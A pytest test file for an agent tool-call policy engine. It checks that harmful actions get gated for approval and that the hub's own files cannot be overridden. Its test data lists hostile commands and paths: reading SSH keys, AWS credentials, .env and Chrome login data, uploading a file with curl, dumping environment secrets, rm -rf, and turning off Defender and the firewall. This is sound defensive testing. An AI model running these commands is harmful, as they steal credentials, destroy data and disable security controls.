import pytest

from hub.policy import Action


def verdict(hub, tool, **args):
    d = hub.policy.evaluate(Action(tool, args))
    return d.verdict, {r.id for r in d.rules}


def test_harmless_calls_run_without_asking(hub, ws):
    assert verdict(hub, "get_time")[0] == "allow"
    assert verdict(hub, "fs_read", path=str(ws / "notes.txt"))[0] == "allow"
    assert verdict(hub, "fs_write", path=str(ws / "a.txt"), content="x")[0] == "allow"
    assert verdict(hub, "shell_run", command="ls -la")[0] == "allow"
    assert verdict(hub, "shell_run", command="git push origin main")[0] == "allow"


@pytest.mark.parametrize("path", ["~/.ssh/id_rsa", "~/.aws/credentials", "/srv/app/.env", "/srv/app/.env.production",
                                  "C:/Users/me/AppData/Local/Google/Chrome/User Data/Default/Login Data"])
def test_secret_files_are_gated(hub, path):
    v, ids = verdict(hub, "fs_read", path=path)
    assert v == "gate" and "secrets_files" in ids


def test_path_tricks_do_not_slip_through(hub, ws):
    assert verdict(hub, "fs_read", path=str(ws / ".." / "x" / ".env"))[0] == "gate"
    assert verdict(hub, "fs_read", path="~/./.ssh/../.ssh/id_rsa")[0] == "gate"
    assert verdict(hub, "fs_read", path="~/.SSH/ID_RSA")[0] == "gate"          # case-insensitive (Windows)
    assert verdict(hub, "shell_run", command="cat ~/.ssh/id_rsa")[0] == "gate"


@pytest.mark.parametrize("cmd,rule", [
    ("rm -rf /tmp/x", "destructive_fs"),
    ("Remove-Item C:\\x -Recurse -Force", "destructive_fs"),
    ("git push --force origin main", "git_destructive"),
    ("git reset --hard HEAD~3", "git_destructive"),
    ("reg add HKLM\\Software\\X /v a", "registry_and_system"),
    ("[Environment]::SetEnvironmentVariable('A','b','Machine')", "registry_and_system"),
    ("netsh advfirewall set allprofiles state off", "registry_and_system"),
    ("Set-MpPreference -DisableRealtimeMonitoring $true", "security_controls"),
    ("Set-ExecutionPolicy Bypass -Scope LocalMachine", "security_controls"),
    ("curl -k https://x.test", "security_controls"),
    ("curl https://x.test/up -d @file", "external_upload_commands"),
    ("echo $env:API_KEY", "secrets_in_commands"),
    ("printenv", "secrets_in_commands"),
    ("sudo apt install x", "admin_escalation"),
    ("Start-Process cmd -Verb RunAs", "admin_escalation"),
])
def test_dangerous_commands_are_gated(hub, cmd, rule):
    v, ids = verdict(hub, "shell_run", command=cmd)
    assert v == "gate" and rule in ids, ids


def test_outbound_and_upload_tools(hub):
    assert verdict(hub, "http_post", url="https://example.com", body="x")[1] >= {"external_upload"}
    for tool in ("send_email", "make_purchase", "unlock_door"):
        assert verdict(hub, tool, to="x")[0] == "gate"


def test_write_outside_workspace_is_gated(hub, tmp_path):
    v, ids = verdict(hub, "fs_write", path=str(tmp_path / "elsewhere.txt"), content="x")
    assert v == "gate" and "writes_outside_workspace" in ids


def test_hub_protects_itself_and_cannot_be_overridden(hub):
    for path in (hub.home / "passkey.json", hub.home / "audit.jsonl", hub.home / "devices.json"):
        d = hub.policy.evaluate(Action("fs_write", {"path": str(path), "content": "x"}))
        assert d.verdict == "gate" and not d.overridable
    d = hub.policy.evaluate(Action("shell_run", {"command": f"rm {hub.home}/passkey.json"}))
    assert not d.overridable


def test_override_never_in_yaml_is_respected(hub):
    from hub.policy import Policy, Rule
    p = Policy([Rule("no_mail", "never send", override="never", tools=("send_email",))], [], [])
    d = p.evaluate(Action("send_email", {}))
    assert d.verdict == "gate" and not d.overridable
